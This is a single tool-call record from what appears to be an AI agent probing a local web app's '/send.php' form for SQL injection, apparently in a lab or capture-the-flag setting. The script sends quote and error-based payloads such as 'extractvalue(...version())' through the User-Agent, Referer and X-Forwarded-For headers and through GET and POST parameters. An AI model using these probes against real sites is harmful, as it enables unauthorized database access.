# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"bash","directly_call_tool_params":{"accepted-exit-codes":"0,1","command":"python3 - \u003c\u003c'PY'\nimport http.client, urllib.parse\ndef req(method,path,body=None,headers=None):\n    h={'Content-Type':'application/x-www-form-urlencoded'} if body else {}\n    if headers: h.update(headers)\n    c=http.client.HTTPConnection('127.0.0.1',32867,timeout=10)\n    c.request(method,path,body,h)\n    r=c.getresponse(); b=r.read().decode(errors='replace'); c.close()\n    return r.status, len(b), ('Contact sent successfully' in b), ('Welcome!' in b)\n# UA / Referer 头注入\nfor ua in [\"test'\", \"test' AND 1=1-- \", \"test' and extractvalue(1,concat(0x7e,version()))-- \"]:\n    print('UA',repr(ua), req('POST','/send.php','email=a%40b.com\u0026fullname=test\u0026phone=123\u0026subject=t',{'User-Agent':ua}))\nfor ref in [\"test'\", \"test' and 1=1-- \"]:\n    print('REF',repr(ref), req('POST','/send.php','email=a%40b.com\u0026fullname=test\u0026phone=123\u0026subject=t',{'Referer':ref}))\n# X-Forwarded-For\nprint('XFF', req('POST','/send.php','email=a%40b.com\u0026fullname=test\u0026phone=123\u0026subject=t',{'X-Forwarded-For':\"test'\"}))\n# GET 参数注入\nfor q in ['?fullname=test\\'','?email=a\\'','?id=1\\'','?search=test\\'','?user=test\\'']:\n    print('GET', q, req('GET','/send.php'+q))\n# POST 额外参数\nfor extra in ['id','user','search','q','name']:\n    body='email=a%40b.com\u0026fullname=test\u0026phone=123\u0026subject=t\u0026%s=1\\''%extra\n    print('POST extra',extra, req('POST','/send.php',body))\nPY"},"identifier":"header_param_injection_probe"}
```

